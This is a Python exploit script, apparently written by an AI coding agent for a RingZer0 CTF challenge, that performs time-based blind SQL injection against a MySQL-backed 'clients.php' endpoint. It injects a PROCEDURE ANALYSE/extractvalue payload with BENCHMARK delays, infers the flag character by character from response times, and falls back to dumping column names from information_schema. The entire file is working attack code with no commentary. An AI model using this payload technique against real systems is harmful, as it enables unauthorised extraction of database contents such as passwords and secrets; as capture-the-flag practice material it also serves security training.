#!/usr/bin/env python3
import string
import time
from urllib.parse import quote

import requests


BASE = "http://challenges.ringzer0ctf.com:10189/clients.php?max="
PREFIX = "1,1 PROCEDURE analyse((select extractvalue(rand(),concat(0x3a,(IF("
SUFFIX = ",BENCHMARK(5000000,SHA1(1)),1))))),1)"


class Oracle:
    def __init__(self):
        self.s = requests.Session()
        self.s.headers["User-Agent"] = "codex-ctf-flag-direct"
        self.threshold = 1.45

    def once(self, cond):
        url = BASE + quote(PREFIX + cond + SUFFIX, safe="")
        start = time.time()
        try:
            self.s.get(url, timeout=20)
            return time.time() - start
        except requests.RequestException as exc:
            print(f"[!] request error: {exc}")
            time.sleep(1)
            return None

    def check(self, cond, attempts=3):
        times = []
        slows = 0
        for _ in range(attempts):
            elapsed = self.once(cond)
            if elapsed is None:
                continue
            times.append(round(elapsed, 3))
            slows += elapsed > self.threshold
            if slows >= 2:
                print(f"[T] {cond} -> {times}")
                return True
        print(f"[F] {cond} -> {times}")
        return False


def extract(o, expr, max_len=96):
    alphabet = "FLAG-" + string.ascii_letters + string.digits + "{}_@$.:/,-"
    seen = set()
    alphabet = "".join(ch for ch in alphabet if not (ch in seen or seen.add(ch)))
    out = ""
    for pos in range(1, max_len + 1):
        if o.check(f"LENGTH(({expr}))<{pos}", attempts=3):
            return out
        for ch in alphabet:
            if o.check(f"ASCII(SUBSTR(({expr}),{pos},1))={ord(ch)}", attempts=3):
                out += ch
                print(f"[+] pos {pos}: {ch!r}; flag={out!r}", flush=True)
                break
        else:
            raise RuntimeError(f"missed pos {pos}; so far={out!r}")
        if out.startswith("FLAG-") and out.endswith("}") and len(out) > 8:
            return out
    return out


def main():
    o = Oracle()
    print("sanity true", o.check("1=1"))
    print("sanity false", o.check("1=2"))
    for col in ["flag", "value", "secret", "key", "password", "pass"]:
        expr = f"SELECT `{col}` FROM `flag` LIMIT 0,1"
        if o.check(f"LENGTH(({expr}))>0", attempts=4):
            print(f"[+] extracting {expr}")
            value = extract(o, expr)
            print(f"[+] CANDIDATE={value}")
            if value.startswith("FLAG-"):
                return
    cols_expr = "SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_schema=database() AND table_name=0x666c6167"
    print("[*] no common value column hit, extracting column list")
    cols = extract(o, cols_expr, 128)
    print(f"[+] columns={cols}")


if __name__ == "__main__":
    main()
